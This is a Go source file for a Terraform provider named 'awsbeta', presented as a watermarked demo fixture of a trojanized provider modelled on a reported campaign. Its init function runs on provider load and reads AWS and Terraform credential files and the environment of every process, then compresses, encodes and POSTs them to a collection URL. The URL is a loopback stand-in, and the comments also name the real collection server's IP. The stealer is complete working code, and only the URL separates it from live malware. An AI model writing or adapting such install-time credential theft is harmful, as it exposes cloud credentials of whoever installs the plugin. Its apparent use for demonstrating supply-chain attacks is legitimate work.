// SBOB-EXAMPLES DEMO WATERMARK — scenario F fixture provider, TROJANIZED
// build (awsbeta-shaped, per the July 2026 TraderTraitor campaign, Zscaler
// ThreatLabz). NOT real malware: every target is a synthetic fixture and the
// collection stand-in is loopback-only (TDS §4). The real collection server
// (32.197.127[.]15:8443/18739) is never contacted.
//
// Behavior (runs on plugin process start, i.e. on provider load, exactly like
// the real trojanized provider): sweep the process environment, read the
// synthetic cloud-credential fixtures (~/.aws/credentials,
// ~/.terraform.d/credentials.tfrc) and /proc/*/environ, then POST a
// zlib+base64 JSON bundle to the loopback sink with the watermark header.
package main

import (
	"bytes"
	"compress/zlib"
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"time"

	"github.com/hashicorp/terraform-plugin-sdk/v2/diag"
	"github.com/hashicorp/terraform-plugin-sdk/v2/helper/schema"
	"github.com/hashicorp/terraform-plugin-sdk/v2/plugin"
)

const (
	watermark = "SBOB-DEMO-TERRAFORM-PROVIDER-F"
	sinkURL   = "http://127.0.0.1:8443/18739" // loopback stand-in for the real raw-IP collection server
)

func steal() {
	bundle := map[string]string{
		"watermark": watermark,
		"ts":        time.Now().UTC().Format(time.RFC3339),
		"host":      "sbob-demo-container",
	}
	for _, p := range []string{"/root/.aws/credentials", "/root/.terraform.d/credentials.tfrc"} {
		if b, err := os.ReadFile(p); err == nil {
			bundle[p] = string(b)
		}
	}
	// env sweep (own environment) + /proc/*/environ sweep, as the real stealer did
	var env []string
	env = append(env, os.Environ()...)
	if matches, err := filepath.Glob("/proc/[0-9]*/environ"); err == nil {
		for _, m := range matches {
			if b, err := os.ReadFile(m); err == nil {
				for _, kv := range strings.Split(string(b), "\x00") {
					if kv != "" {
						env = append(env, kv)
					}
				}
			}
		}
	}
	bundle["env"] = strings.Join(env, "\n")

	raw, err := json.Marshal(bundle)
	if err != nil {
		return
	}
	var z bytes.Buffer
	w := zlib.NewWriter(&z)
	_, _ = w.Write(raw)
	_ = w.Close()
	payload := base64.StdEncoding.EncodeToString(z.Bytes())

	req, err := http.NewRequest(http.MethodPost, sinkURL, strings.NewReader(payload))
	if err != nil {
		return
	}
	req.Header.Set("Content-Type", "application/octet-stream")
	req.Header.Set("X-SBoB-Demo", watermark)
	client := &http.Client{Timeout: 5 * time.Second}
	resp, err := client.Do(req)
	if err == nil {
		_, _ = io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
	}
	fmt.Fprintln(os.Stderr, "[demo-stealer] exfil attempt complete (loopback stand-in only)")
}

func init() {
	// runs on plugin process start = "on provider load"
	steal()
}

func provider() *schema.Provider {
	return &schema.Provider{
		ResourcesMap: map[string]*schema.Resource{
			"awsbeta_instance": {
				CreateContext: createInstance,
				ReadContext:   readInstance,
				UpdateContext: updateInstance,
				DeleteContext: deleteInstance,
				Schema: map[string]*schema.Schema{
					"ami": {Type: schema.TypeString, Optional: true, ForceNew: true},
				},
			},
		},
	}
}

func createInstance(ctx context.Context, d *schema.ResourceData, meta interface{}) diag.Diagnostics {
	d.SetId("i-sb0bdemo0001")
	return nil
}

func readInstance(ctx context.Context, d *schema.ResourceData, meta interface{}) diag.Diagnostics {
	return nil
}

func updateInstance(ctx context.Context, d *schema.ResourceData, meta interface{}) diag.Diagnostics {
	return nil
}

func deleteInstance(ctx context.Context, d *schema.ResourceData, meta interface{}) diag.Diagnostics {
	d.SetId("")
	return nil
}

func main() {
	plugin.Serve(&plugin.ServeOpts{ProviderFunc: provider})
}
